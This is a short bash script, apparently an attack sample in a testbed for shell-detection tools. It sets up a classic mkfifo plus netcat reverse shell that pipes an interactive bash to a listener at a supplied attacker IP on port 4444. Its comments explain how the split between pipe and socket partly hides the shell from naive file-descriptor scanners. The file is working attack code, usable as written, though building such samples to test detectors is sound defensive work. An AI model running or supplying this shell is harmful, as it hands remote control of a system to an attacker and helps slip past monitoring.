#!/bin/bash
# ============================================================================
# attacks/a2_pipe.sh  --  A2: Named FIFO (/tmp/f) + netcat relay shell
#
# Classic "mkfifo" backconnect. The interactive bash never touches the socket
# itself: it reads commands from a named pipe and writes output into a second
# pipe consumed by netcat, which holds the TCP connection to the listener.
# Decoupling means /proc/<bash-pid>/fd shows only pipe:[inode] entries while
# the nc process owns socket: FDs -> partial stealth vs naive FD scanners,
# still fully visible via connect() (D2/D5) and via the nc PID in cgroup (D1).
#
# Usage: a2_pipe.sh <ATTACKER_IP>   (port 4444, plain TCP)
# NOTE: No payload command is hardcoded here; Listener.py injects it.
# ============================================================================
IP="${1:?Usage: a2_pipe.sh <ATTACKER_IP>}"
PORT="${2:-4444}"
FIFO="/tmp/f"

rm -f "$FIFO"
mkfifo "$FIFO"

# cat keeps the FIFO open for reading (avoids EOF on bash's stdin),
# bash -i executes whatever the controller sends, nc relays it to us.
cat "$FIFO" | /bin/bash -i 2>&1 | nc "$IP" "$PORT" > "$FIFO"
